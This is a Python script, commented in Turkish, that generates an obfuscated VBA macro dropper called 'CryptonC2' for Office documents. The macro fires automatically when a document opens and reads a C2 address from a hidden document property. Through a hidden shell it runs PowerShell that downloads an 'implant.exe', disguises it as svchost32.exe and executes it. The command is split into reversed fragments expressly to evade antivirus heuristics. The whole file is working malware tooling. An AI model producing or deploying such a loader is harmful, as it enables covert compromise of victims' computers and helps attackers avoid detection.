# -*- coding: utf-8 -*-
"""v4: Makro obfuskasyon - Chr() yerine StrReverse parcalari.
Amphitryon tarzi 'Chr dongusu' heuristiklerini atlatmak icin
PS komutu rastgele parcalara bolunup TERS olarak VBA'ya gomulur.
Kaynakta powershell/download/registry metni yoktur."""

import sys

PS = ("powershell -w hidden -nop -c " + chr(34) +
      "$f=$env:appdata+'" + chr(92) + "svchost32.exe';"
      "(New-Object Net.WebClient).DownloadFile('" + "%U%" +
      "/implant.exe',$f);"
      "saps $f '" + "%U%" + "' -w h" + chr(34))

# PS'i rastgele boyutlu parcalara bol, her birini ters cevir
random_sizes = [9, 13, 7, 11, 8, 14, 6, 12, 10, 15, 7, 9, 13, 8, 11, 6]
chunks = []
i = 0
si = 0
while i < len(PS):
    n = random_sizes[si % len(random_sizes)]
    chunks.append(PS[i:i + n][::-1])   # ters cevrilmis parca
    i += n
    si += 1

# VBA string literal kacislari: " -> ""
def vba_str(s):
    return '"' + s.replace('"', '""') + '"'

calls = " & ".join(f'StrReverse({vba_str(c)})' for c in chunks)

vba = r'''Attribute VB_Name = "CryptonMod"
Option Explicit

' =====================================================
'  CryptonC2 - Makro Yukleyici (Word / Excel / PowerPoint)
'  C2 adresi dokumanin "CryptonC2" ozel ozelliginden okunur.
'  Kaynakta anlamli komut metni YOKTUR: komut rastgele
'  parcalara bolunmus ve ters cevrilmis halde gomulur,
'  calisma aninda StrReverse ile birlestirilir (AV dostu).
'  Implant: tek dosyalik .exe (hedefte Python gerekmez).
' =====================================================

Private ranFlag As Boolean

Private Function GetC2() As String
    On Error Resume Next
    Dim v As Variant
    v = ""
    v = ActiveDocument.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    If Len(v) = 0 Then v = ThisWorkbook.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    If Len(v) = 0 Then v = ActivePresentation.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    GetC2 = CStr(v)
End Function

Public Sub AutoOpen()
    CryptonRun
End Sub

Public Sub Workbook_Open()
    CryptonRun
End Sub

Public Sub Auto_Open()
    CryptonRun
End Sub

Public Sub OnSlideShowPageChange(ByVal Wn As Long)
    CryptonRun
End Sub

Public Sub CryptonRun()
    If ranFlag Then Exit Sub
    ranFlag = True
    On Error Resume Next
    Dim u As String
    u = GetC2()
    If Len(u) = 0 Then Exit Sub
    Dim sh As Object
    Set sh = CreateObject(StrReverse("llehS.tpircW"))
    sh.Run BuildCmd(u), 0, False
End Sub

Private Function BuildCmd(u As String) As String
    Dim s As String
    s = %CALLS%
    s = Replace(s, "%U%", u)
    BuildCmd = s
End Function
'''

vba = vba.replace("%CALLS%", calls)
open("macro_vba.bas", "w", encoding="utf-8", newline="\r\n").write(vba)

lines = vba.splitlines()
mx = max(len(l) for l in lines)
print("parca sayisi:", len(chunks), "| en uzun VBA satiri:", mx)
if mx >= 1000:
    sys.exit("HATA: satir limiti asildi!")
print("OK - Chr() kullanilmadi:", "Chr(" not in vba)
